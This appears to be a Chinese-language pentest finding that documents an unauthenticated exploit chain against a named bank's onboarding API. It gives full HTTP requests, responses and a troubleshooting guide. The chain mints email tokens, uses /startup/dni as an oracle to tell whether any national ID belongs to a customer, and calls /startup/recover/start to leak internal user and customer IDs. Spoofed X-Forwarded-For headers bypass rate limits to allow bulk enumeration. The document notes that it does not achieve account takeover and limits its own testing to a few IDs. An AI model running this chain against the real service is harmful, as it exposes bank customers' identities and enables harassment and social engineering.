# Brubank endpoint1 /startup/dni 未授权客户存在性 oracle + /startup/recover/start 匿名泄露内部标识

> 同类目标：Go 写的注册/找回网关，路径 `/<module>/startup`、`/<module>/startup/<step>`，参数位置固定（query vs form），
> 响应是 `{"next_step":"..."}` / `{"status":"..."}` 风格 JSON，前置 Azure Front Door（`x-azure-ref`、`x-cache: CONFIG_NOCACHE`、`x-source: bb`）。

## 脆弱点一句话
`/startup/dni` 只校验 token 是不是"某个有效邮箱确认 token"，**不校验该 token 与所提交 DNI/邮箱的归属**；
分支返回值 `RECOVER`/`ONBOARDING` 直接暴露"该 DNI 是否已是客户"。RECOVER 分支签发的新 token 又在
`/startup/recover/start` 被无归属校验地消费，把客户内部标识（user_id / customer_id）回吐给匿名调用者。

## 完整链路（实测 2026-11-10，task#13 / finding 820）

### 步骤 1 — 匿名铸一枚真实 confirm-email token
```
POST /startup?email=<自控邮箱> HTTP/2
Host: endpoint1.<domain>
X-Forwarded-For: 203.0.113.77
(无 body)
```
```
HTTP/2 200
content-length: 0
x-source: bb
```
收件箱（自控 mail.tm）：
```
from:    info@brubank.com (Brubank)
subject: Verificá tu dirección de Correo Electrónico
正文:    https://<domain>/app/startup/confirm-email/<TOKEN_UUID>
```
说明：这一步本身只是"任意收件人发信"（见 kb 条目 `brubank-endpoint1-startup-unauth-arbitrary-recipient-email-d`），
**价值在于攻击者自控邮箱时能拿到真实 token**，从而进入后面两步。

### 步骤 2 — DNI 存在性 oracle（核心）
```
POST /startup/dni?token=<TOKEN_UUID> HTTP/2
Host: endpoint1.<domain>
Content-Type: application/x-www-form-urlencoded
X-Forwarded-For: 203.0.113.77

dni=<真实客户DNI>&canApplyOnboardingLite=true
```
真实客户（3 枚独立 token 各复现一次，3/3 稳定）：
```
HTTP/2 200    71 bytes
{"next_step":"RECOVER","token":"<UUID>"}
```
非客户阴性对照：
```
POST /startup/dni?token=<另一枚新 token>
dni=20000001&canApplyOnboardingLite=true
→ HTTP/2 200    74 bytes
{"next_step":"ONBOARDING","token":"<UUID>"}
```
判据：**只比 `next_step`，不比状态码/长度**。`RECOVER` = 该 DNI 已注册为银行客户；`ONBOARDING` = 查无此人（可开户）。
两个分支都签发新 token，所以一次取 token 可连续询问多个 DNI（实测同 token 多次可用）。

### 步骤 3 — 匿名启动找回会话，拿稳定内部标识
```
POST /startup/recover/start?token=<步骤2返回的RECOVER token>&deviceToken=11111111-1111-4111-8111-111111111111 HTTP/2
Host: endpoint1.<domain>
```
```
HTTP/2 200
{"status":"ALLOWED",
 ...,
 "user_id":"<UUID>",           ← 该客户稳定内部 ID，重复查询不变
 "flow":"INCODE_AUTH",
 "data":{"customer_id":"<24hex>"}}
```
`deviceToken` 填任意 UUID 都返回 ALLOWED，服务端不校验设备与会话绑定；4 次重复请求 user_id/customer_id 逐字一致
→ 可作为该客户的稳定主键，用于跨接口关联与"该 DNI 确实存在"的二次确证。

### 步骤 4 — 限流绕过（支撑批量）
```
POST /startup?email=<自控>            （不带 XFF）→ HTTP/2 429 / 139 bytes  {"code":52,...}
POST /startup?email=<自控> + X-Forwarded-For: 203.0.113.77 → HTTP/2 200，同一邮箱 25s 内再收 2 封
```
限流键 = `X-Forwarded-For` + 收件邮箱，而非真实源 IP → 可无限铸 token / 无限查询。

## 判据速查
| 观察 | 含义 |
|---|---|
| `/startup/dni` → `next_step=RECOVER` | DNI 是真实客户 |
| `/startup/dni` → `next_step=ONBOARDING` | 非客户（可走开户） |
| `/startup/recover/start` → `status=ALLOWED` + user_id | 匿名替该客户创建了找回会话 |
| 429 + `code 52` | 触发按收件人/XFF 限流，换 XFF 即可 |

## 影响与边界
- **成立**：无账号、无 Cookie、无 OTP、无验证码、无 attest 头，即可 (a) 批量判定任意 8 位 DNI 是否为该行客户；
  (b) 拿到任意客户的稳定 `user_id`/`customer_id`；(c) 对任意客户反复发起找回流程（骚扰、风控/告警污染、后续社工前置）。
- **未成立**：`/startup/recover/start` 落在 `flow=INCODE_AUTH`（人脸/活体）闸前，未绕过 INCODE，
  故**不能据此宣称账号接管**；也没有从该链路取得余额/交易/联系人等业务数据。
- 合规：只做 1~3 个 DNI 的定性证明，不要对真实客户持续打找回流程。

## 与前序结论的修正
此前 kb 条目 `brubank-endpoint1-startup-email-任意收件人邮件派发不可升级-按收件人限流-链接不可控`（negative）
断言"confirm-email token 仅 App 深链消费、HTTP 侧不可用"。本次实测证明该结论只对 `/startup/confirm-email`
一类路径成立：token 在 **`/startup/dni` 上是可用的 HTTP 凭据**，因此该 negative 条目的"不可升级"应降级为
"不可用于账号接管，但可用于存在性 oracle 与找回会话铸造"。

## 前置条件
1. 公网可达 `https://endpoint1.<domain>`；`curl --noproxy '*'`（代理页会造成假 200）。
2. 一个可收信的自控邮箱（mail.tm 免费 API 即可）；无需是目标客户。
3. 待判定的 8 位 DNI（真实客户 DNI 建议打码/最小化使用）。
4. 遇 429 code52 时带 `X-Forwarded-For: <任意单 IP>`。

## 常见失败原因
| 现象 | 原因 |
|---|---|
| 400 `{"code":18}` | email 放进了 body，或 DNI 放进了 query —— 参数位置错，不是鉴权 |
| 200 但恒为 ONBOARDING | token 不是邮件里最新那枚（旧 token 过期）；或 DNI 未补足 8 位（丢前导 0） |
| 429 `code 52` | 按收件邮箱/XFF 限流，换 XFF 或换自控邮箱 |
| 403 / 1484B 拦截页 | 前置 Azure FD/WAF 拦截（看 `x-azure-ref`），不是接口不存在 |
| recover/start 返回非 ALLOWED | RECOVER token 一次性或已过期，回步骤 2 重新取 |